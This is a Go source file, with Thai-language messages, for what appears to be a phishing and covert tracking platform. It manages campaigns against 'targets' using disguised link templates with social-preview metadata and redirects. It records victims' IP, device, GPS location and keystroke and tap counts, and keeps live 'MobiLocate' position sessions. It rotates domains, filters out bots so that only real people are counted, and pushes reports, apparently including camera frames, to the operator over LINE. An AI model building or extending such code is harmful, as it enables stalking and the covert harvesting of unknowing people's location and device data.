// SendCampaignReport sends a campaign summary report
func (s *NotificationService) SendCampaignReport(lineUserID, campaignName, totalClicks, totalData, totalPixels string) error {
	message := fmt.Sprintf(
		"📊 สรุปแคมเปญ: %s\n\n"+
			"🖱️ คลิกทั้งหมด: %s\n"+
			"📊 เก็บข้อมูล: %s รายการ\n"+
			"🖼️ Pixel โหลด: %s ครั้ง\n"+
			"📅 อัปเดต: %s",
		campaignName, totalClicks, totalData, totalPixels,
		time.Now().Format("2006-01-02 15:04:05"),
	)

	return s.sendLINEPush(lineUserID, message)
}

// sendLINEMessage kept for backward compatibility (deprecated — use sendLINEPush)
func (s *NotificationService) sendLINEMessage(userID, message string) error {
	return s.sendLINEPush(userID, message)
}

// SendHitNotification kept for backward compatibility
func (s *NotificationService) SendHitNotification(lineUserID, campaignName, ipAddr, device, lat, lng string) error {
	return s.SendCampaignHitNotification(lineUserID, campaignName, ipAddr, device, "unknown", lat, lng, "0")
}

// SendGPSCoordination kept for backward compatibility
func (s *NotificationService) SendGPSCoordination(lineUserID, campaignName, lat, lng, accuracy string) error {
	return s.SendCampaignHitNotification(lineUserID, campaignName, "N/A", "N/A", "GPS", lat, lng, accuracy)
}

// TemplateService handles template CRUD operations
type TemplateService struct {
	ctx context.Context
}

func NewTemplateService() *TemplateService {
	return &TemplateService{ctx: context.Background()}
}

func (s *TemplateService) CreateTemplate(name, slug, category, subcategory, description, htmlBody, ogTitle, ogDescription, ogImageURL, redirectURL, displayURL, permissions, templateType, previewURL, userID string) (*database.Template, error) {
	templateUUID := uuid.New()
	template := &database.Template{
		ID:            templateUUID,
		Name:          name,
		Slug:          slug,
		Category:      category,
		Subcategory:   utils.StringPtr(subcategory),
		Description:   utils.StringPtr(description),
		HTMLBody:      htmlBody,
		OGTitle:       utils.StringPtr(ogTitle),
		OGDescription: utils.StringPtr(ogDescription),
		OGImageURL:    utils.StringPtr(ogImageURL),
		RedirectURL:   utils.StringPtr(redirectURL),
		DisplayURL:    utils.StringPtr(displayURL),
		Permissions:   permissions,
		TemplateType:  templateType,
		PreviewURL:    utils.StringPtr(previewURL),
		Status:        "active",
		Version:       1,
		UserID:        uuid.MustParse(userID),
		CreatedAt:     time.Now(),
		UpdatedAt:     time.Now(),
	}

	_, err := database.DB.Exec(
		`INSERT INTO templates (id, name, slug, category, subcategory, description, html_body, head_tags,
		 og_title, og_description, og_image_url, redirect_url, display_url, permissions, template_type,
		 preview_url, status, version, user_id, created_at, updated_at)
		 VALUES (?, ?, ?, ?, ?, ?, ?, '{{.}}', ?, ?, ?, ?, ?, ?, ?, ?, 'active', 1, ?, CURRENT_TIMESTAMP, CURRENT_TIMESTAMP)`,
		templateUUID.String(), name, slug, category, subcategory, description, htmlBody,
		ogTitle, ogDescription, ogImageURL, redirectURL, displayURL, permissions, templateType,
		previewURL, uuid.MustParse(userID).String())
	if err != nil {
		return nil, err
	}

	return template, nil
}

func (s *TemplateService) GetTemplateBySlug(slug string) (*database.Template, error) {
	var template database.Template
	var idStr, nameStr, slugStr, categoryStr string
	var statusStr, versionStr string
	var createdAtStr, updatedAtStr string
	var subCat, desc, headTags, ogTitle, ogDesc, ogImg, redirectURL, previewURL *string
	var permissionsStr, templateTypeStr string
	var userIdStr *string

	err := database.DB.QueryRow(
		"SELECT id, name, slug, category, subcategory, description, html_body, "+
			"head_tags, og_title, og_description, og_image_url, redirect_url, "+
			"permissions, template_type, preview_url, status, version, user_id, "+
			"created_at, updated_at "+
			"FROM templates WHERE slug = ? AND status = 'active'",
		slug,
	).Scan(
		&idStr, &nameStr, &slugStr, &categoryStr,
		&subCat, &desc, &template.HTMLBody,
		&headTags, &ogTitle, &ogDesc,
		&ogImg, &redirectURL, &permissionsStr,
		&templateTypeStr, &previewURL, &statusStr,
		&versionStr, &userIdStr, &createdAtStr, &updatedAtStr,
	)
	if err != nil {
		return nil, err
	}

	template.ID, _ = uuid.Parse(idStr)
	template.Name = nameStr
	template.Slug = slugStr
	template.Category = categoryStr
	template.Subcategory = subCat
	template.Description = desc
	template.HeadTags = headTags
	template.OGTitle = ogTitle
	template.OGDescription = ogDesc
	template.OGImageURL = ogImg
	template.RedirectURL = redirectURL
	template.Permissions = permissionsStr
	template.TemplateType = templateTypeStr
	template.PreviewURL = previewURL
	template.Status = statusStr
	template.Version, _ = strconv.Atoi(versionStr)
	if userIdStr != nil {
		template.UserID, _ = uuid.Parse(*userIdStr)
	}

	if t, e := time.Parse(time.RFC3339, createdAtStr); e == nil {
		template.CreatedAt = t
	} else if t2, e2 := time.Parse("2006-01-02 15:04:05", createdAtStr); e2 == nil {
		template.CreatedAt = t2
	}
	if t, e := time.Parse(time.RFC3339, updatedAtStr); e == nil {
		template.UpdatedAt = t
	} else if t2, e2 := time.Parse("2006-01-02 15:04:05", updatedAtStr); e2 == nil {
		template.UpdatedAt = t2
	}

	return &template, nil
}

func (s *TemplateService) UpdateTemplateVersion(templateID, htmlBody, changes, userID string) error {
	// Get current template
	var current database.Template
	err := database.DB.QueryRow(
		"SELECT version, html_body FROM templates WHERE id = ?", templateID).Scan(&current.Version, &current.HTMLBody)
	if err != nil {
		return err
	}

	// Save current version
	_, err = database.DB.Exec(
		`INSERT INTO template_versions (template_id, version, html_body, changes, created_by)
		 VALUES (?, ?, ?, ?, ?)`,
		templateID, current.Version, current.HTMLBody, changes, userID)
	if err != nil {
		return err
	}

	// Update template
	_, err = database.DB.Exec(
		"UPDATE templates SET html_body = ?, version = version + 1, updated_at = CURRENT_TIMESTAMP WHERE id = ?",
		htmlBody, templateID)
	return err
}

// MobiLocateService handles MobiLocate session management
type MobiLocateService struct {
	ctx         context.Context
	redisClient *redis.Client
}

func NewMobiLocateService() *MobiLocateService {
	return &MobiLocateService{
		ctx:         context.Background(),
		redisClient: database.Redis,
	}
}

func (s *MobiLocateService) CreateSession(targetID, deviceID, deviceName, deviceModel, userID string) (*database.MobiLocateSession, error) {
	sessionUUID := uuid.New()
	targetUUID := stringToUUID(targetID)
	session := &database.MobiLocateSession{
		ID:          sessionUUID,
		TargetID:    &targetUUID,
		DeviceID:    &deviceID,
		DeviceName:  &deviceName,
		DeviceModel: &deviceModel,
		UserID:      uuid.MustParse(userID),
		Status:      "connecting",
		CreatedAt:   time.Now(),
		UpdatedAt:   time.Now(),
	}

	// Try to parse os_version from device model (basic extraction)
	osVer := ""
	if deviceModel != "" {
		osVer = "Android"
	}

	_, err := database.DB.Exec(
		`INSERT INTO mobilocate_sessions (id, target_id, device_id, device_name, device_model, os_version,
		 status, battery_level, session_started, user_id, created_at, updated_at)
		 VALUES (?, ?, ?, ?, ?, ?, 'connecting', 0, CURRENT_TIMESTAMP, ?, CURRENT_TIMESTAMP, CURRENT_TIMESTAMP)`,
		sessionUUID.String(), nullableUUID(targetUUID), deviceID, deviceName, deviceModel, osVer,
		uuid.MustParse(userID).String())
	if err != nil {
		return nil, err
	}

	return session, nil
}

func (s *MobiLocateService) UpdatePosition(sessionID, lat, lng, accuracy string) error {
	if database.Redis == nil {
		return nil
	}
	return database.Redis.HSet(s.ctx,
		fmt.Sprintf("mobilocate:position:%s", sessionID),
		map[string]interface{}{
			"lat":      lat,
			"lng":      lng,
			"accuracy": accuracy,
			"time":     time.Now().Unix(),
		},
	).Err()
}

func (s *MobiLocateService) GetPosition(sessionID string) (map[string]interface{}, error) {
	result := make(map[string]interface{})

	// In SQLite/local mode, Redis is nil — query DB directly
	if s.redisClient == nil {
		var lat, lng, accuracy, altitude, speed, heading float64
		var source, timestampStr string
		err := database.DB.QueryRow(
			"SELECT latitude, longitude, accuracy, altitude, speed, heading, source, "+
				"timestamp FROM location_history WHERE session_id = ? ORDER BY timestamp DESC LIMIT 1",
			sessionID).Scan(
			&lat, &lng, &accuracy, &altitude, &speed, &heading, &source, &timestampStr)
		if err != nil {
			return result, err
		}
		result["latitude"] = lat
		result["longitude"] = lng
		result["accuracy"] = accuracy
		result["altitude"] = altitude
		result["speed"] = speed
		result["heading"] = heading
		result["source"] = source
		result["timestamp"] = timestampStr
		return result, nil
	}

	data, err := s.redisClient.HGetAll(context.Background(), fmt.Sprintf("mobilocate:position:%s", sessionID)).Result()
	if err != nil {
		return nil, err
	}

	for k, v := range data {
		result[k] = v
	}
	return result, nil
}

// AnalyticsService handles analytics queries
type AnalyticsService struct {
	ctx context.Context
}

func NewAnalyticsService() *AnalyticsService {
	return &AnalyticsService{ctx: context.Background()}
}

func (s *AnalyticsService) GetDashboardStats(userID string) (map[string]interface{}, error) {
	stats := make(map[string]interface{})

	// Get campaign counts — if userID is empty, count all
	var totalCampaigns, activeCampaigns int
	var campaignQuery string
	if userID == "" {
		campaignQuery = "SELECT COUNT(*), COUNT(CASE WHEN status = 'active' THEN 1 END) FROM campaigns"
	} else {
		campaignQuery = "SELECT COUNT(*), COUNT(CASE WHEN status = 'active' THEN 1 END) FROM campaigns WHERE user_id = ?"
	}
	var queryArgs []interface{}
	if userID != "" {
		queryArgs = append(queryArgs, userID)
	}

	err := database.DB.QueryRow(campaignQuery, queryArgs...).Scan(&totalCampaigns, &activeCampaigns)
	if err != nil {
		return nil, err
	}

	// Get total clicks
	var totalClicks int
	var clicksQuery string
	if userID == "" {
		clicksQuery = "SELECT COALESCE(SUM(click_count), 0) FROM campaigns"
	} else {
		clicksQuery = "SELECT COALESCE(SUM(click_count), 0) FROM campaigns WHERE user_id = ?"
	}
	database.DB.QueryRow(clicksQuery, queryArgs...).Scan(&totalClicks)

	// Get total data records
	var totalData int
	var dataQuery string
	if userID == "" {
		dataQuery = "SELECT COUNT(*) FROM data_records"
	} else {
		dataQuery = "SELECT COUNT(*) FROM data_records WHERE campaign_id IN (SELECT id FROM campaigns WHERE user_id = ?)"
	}
	database.DB.QueryRow(dataQuery, queryArgs...).Scan(&totalData)

	stats["total_campaigns"] = totalCampaigns
	stats["active_campaigns"] = activeCampaigns
	stats["total_clicks"] = totalClicks
	stats["total_data"] = totalData

	return stats, nil
}

// Helper functions
func stringToUUID(s string) uuid.UUID {
	if s == "" {
		return uuid.Nil
	}
	u, err := uuid.Parse(s)
	if err != nil {
		return uuid.Nil
	}
	return u
}

// DomainService handles domain rotation
type DomainService struct {
	cfg *config.Config
	ctx context.Context
}

func NewDomainService() *DomainService {
	return &DomainService{ctx: context.Background()}
}

func (s *DomainService) RotateDomains() ([]string, error) {
	var domains []string
	rows, err := database.DB.Query(
		"SELECT domain FROM domains WHERE status = 'active' ORDER BY rotation_count ASC, created_at ASC")
	if err != nil {
		return nil, err
	}
	defer rows.Close()

	for rows.Next() {
		var domain string
		if err := rows.Scan(&domain); err != nil {
			continue
		}
		domains = append(domains, domain)
	}
	rows.Close()

	// Bump the usage counter so the least-used domain is chosen next time.
	if len(domains) > 0 {
		if _, err := database.DB.Exec(
			`UPDATE domains SET rotation_count = rotation_count + 1, updated_at = CURRENT_TIMESTAMP
			 WHERE domain = ?`, domains[0]); err != nil {
			log.Warn().Err(err).Str("domain", domains[0]).Msg("Failed to bump domain rotation counter")
		}
	}

	return domains, nil
}

// HealthCheckDomain records a reachability probe result for a domain.
func (s *DomainService) HealthCheckDomain(domain, status string) error {
	_, err := database.DB.Exec(
		`UPDATE domains SET health_checks = health_checks + 1, status = ?,
		 last_health_check = CURRENT_TIMESTAMP, updated_at = CURRENT_TIMESTAMP
		 WHERE domain = ?`, status, domain)
	return err
}

// WorkflowService handles end-to-end campaign workflow
type WorkflowService struct {
	cfg *config.Config
	ctx context.Context
}

func NewWorkflowService(cfg *config.Config) *WorkflowService {
	return &WorkflowService{cfg: cfg, ctx: context.Background()}
}

func (s *WorkflowService) CreateCampaignWorkflow(targetID, templateID, name, link, userID string) (string, error) {
	// Step 1: Create campaign
	campaign, err := NewCampaignService(s.cfg).CreateCampaign(targetID, templateID, name, link, userID)
	if err != nil {
		return "", err
	}

	// Step 2: Generate short link
	// Step 3: Queue notification
	// Step 4: Return campaign details

	return campaign.ShortLink, nil
}

// modelLine prints the handset model together with where it came from, because
// "unknown" means very different things depending on the source: a UA string
// cannot carry the model on iOS, while a client hint can on Android.
func modelLine(model, source string) string {
	if strings.TrimSpace(model) == "" || model == "unknown" {
		return "ไม่ทราบ (เบราว์เซอร์ไม่เปิดเผย)"
	}
	if source == "client-hints" {
		return model + " (จาก client hints)"
	}
	return model + " (จาก User-Agent)"
}

// carrierLine resolves the network operator. The page itself cannot read the
// SIM, so the carrier always comes from the IP lookup; a Mobile flag just says
// whether the address belongs to a cellular range.
func carrierLine(isp, org, mobile, unknown string) string {
	name := strings.TrimSpace(isp)
	if name == "" || name == unknown {
		name = strings.TrimSpace(org)
	}
	if name == "" || name == unknown {
		return unknown + " (IP ไม่ระบุผู้ให้บริการ)"
	}
	if mobile == "true" {
		return name + " · เครือข่ายมือถือ"
	}
	return name
}

// connKind turns the SIM/connection block into the human distinction the operator
// cares about: WiFi or cellular. navigator.connection.type is Chromium-only, so
// this is often empty and the report simply omits it rather than guessing.
func connKind(simJSON string) string {
	if strings.TrimSpace(simJSON) == "" {
		return ""
	}
	var sim struct {
		ConnectionType string `json:"connectionType"`
		EffectiveType  string `json:"effectiveType"`
	}
	if json.Unmarshal([]byte(simJSON), &sim) != nil {
		return ""
	}
	switch strings.ToLower(strings.TrimSpace(sim.ConnectionType)) {
	case "wifi":
		return " · WiFi"
	case "cellular":
		return " · เครือข่ายมือถือ"
	case "ethernet":
		return " · สาย LAN"
	case "none":
		return " · ออฟไลน์"
	}
	return ""
}

// botReport summarises the automation signals into one Thai line. The point is to
// answer "is this a real person or a crawler?" at a glance: a record that a bot
// fetched should not be treated like a target who opened the link.
func botReport(raw string) string {
	raw = strings.TrimSpace(raw)
	if raw == "" || raw == "{}" || raw == "null" {
		return ""
	}
	var bot map[string]interface{}
	if json.Unmarshal([]byte(raw), &bot) != nil {
		return ""
	}
	truthy := func(key string) bool {
		v, ok := bot[key].(bool)
		return ok && v
	}
	var flags []string
	if truthy("webdriver") {
		flags = append(flags, "webdriver")
	}
	if truthy("headless_chrome") || truthy("headless") || truthy("headless_generic") {
		flags = append(flags, "headless UA")
	}
	if truthy("call_phantom") {
		flags = append(flags, "PhantomJS")
	}
	if truthy("nightmare") {
		flags = append(flags, "Nightmare")
	}
	if truthy("selenium") {
		flags = append(flags, "Selenium")
	}
	if truthy("software_gl") {
		flags = append(flags, "software GL")
	}
	if len(flags) == 0 {
		// No positive automation signal. plugins_empty alone is weak (mobile
		// browsers report none), so it is not listed as a bot indicator.
		return "ไม่พบสัญญาณบอท (น่าเชื่อถือว่าเป็นคนจริง)"
	}
	return "พบสัญญาณบอท: " + strings.Join(flags, ", ")
}

// interactionReport summarises what the visitor actually did while the page was
// open. Dwell time and scroll depth separate a real read from an instant bounce.
func interactionReport(raw string) string {
	raw = strings.TrimSpace(raw)
	if raw == "" || raw == "{}" || raw == "null" {
		return ""
	}
	var it map[string]interface{}
	if json.Unmarshal([]byte(raw), &it) != nil {
		return ""
	}
	num := func(key string) (float64, bool) {
		v, ok := it[key].(float64)
		return v, ok
	}
	var parts []string
	if v, ok := num("visible_ms"); ok && v > 0 {
		secs := v / 1000
		if secs < 60 {
			parts = append(parts, fmt.Sprintf("เปิดค้างไว้ประมาณ %.0f วินาที", secs))
		} else {
			parts = append(parts, fmt.Sprintf("เปิดค้างไว้ประมาณ %.1f นาที", secs/60))
		}
	}
	if v, ok := num("scroll_depth_pct"); ok && v > 0 {
		parts = append(parts, fmt.Sprintf("เลื่อนอ่านถึง %.0f%%", v))
	}
	if v, ok := num("clicks"); ok && v > 0 {
		parts = append(parts, fmt.Sprintf("แตะ %d ครั้ง", int(v)))
	}
	if v, ok := num("keydown_events"); ok && v > 0 {
		parts = append(parts, fmt.Sprintf("พิมพ์ %d ครั้ง", int(v)))
	}
	if len(parts) == 0 {
		return ""
	}
	return strings.Join(parts, " · ")
}

// environmentReport summarises display and rendering capabilities. The colour
// gamut and scheme help name the handset class; forced colours and reduced motion
// describe how the user has their system configured.
func environmentReport(raw string) string {
	raw = strings.TrimSpace(raw)
	if raw == "" || raw == "{}" || raw == "null" {
		return ""
	}
	var env map[string]interface{}
	if json.Unmarshal([]byte(raw), &env) != nil {
		return ""
	}
	var parts []string
	if gamut, ok := env["color_gamut"].(string); ok && gamut != "" {
		label := map[string]string{"rec2020": "Rec.2020", "p3": "Display P3", "srgb": "sRGB"}[gamut]
		if label == "" {
			label = gamut
		}
		parts = append(parts, "จอ "+label)
	}
	if scheme, ok := env["color_scheme"].(string); ok && scheme != "" {
		if scheme == "dark" {
			parts = append(parts, "โหมดมืด")
		}
	}
	if v, ok := env["forced_colors"].(bool); ok && v {
		parts = append(parts, "บังคับสีสูง")
	}
	if v, ok := env["reduced_motion"].(bool); ok && v {
		parts = append(parts, "ลดการเคลื่อนไหว")
	}
	if len(parts) == 0 {
		return ""
	}
	return strings.Join(parts, " · ")
}

// nullableUUID returns nil for an absent uuid so a column that references another
// table stores NULL instead of the all-zero uuid.
//
// The zero uuid is a valid value syntactically and an invalid one referentially: the
// insert fails on the foreign key with a message that says nothing about the real
// cause, which is that the caller did not supply a target.
func nullableUUID(u uuid.UUID) interface{} {
	if u == uuid.Nil {
		return nil
	}
	return u.String()
}

// minLineImageBytes is the smallest image worth handing to LINE.
//
// A real camera frame is tens of kilobytes; a frame that failed to render is a few hundred
// bytes of blank JPEG. LINE rejects the small ones, and one rejected message fails the whole
// push, so the report text would be lost trying to send a picture that is not there.
const minLineImageBytes = 8 * 1024
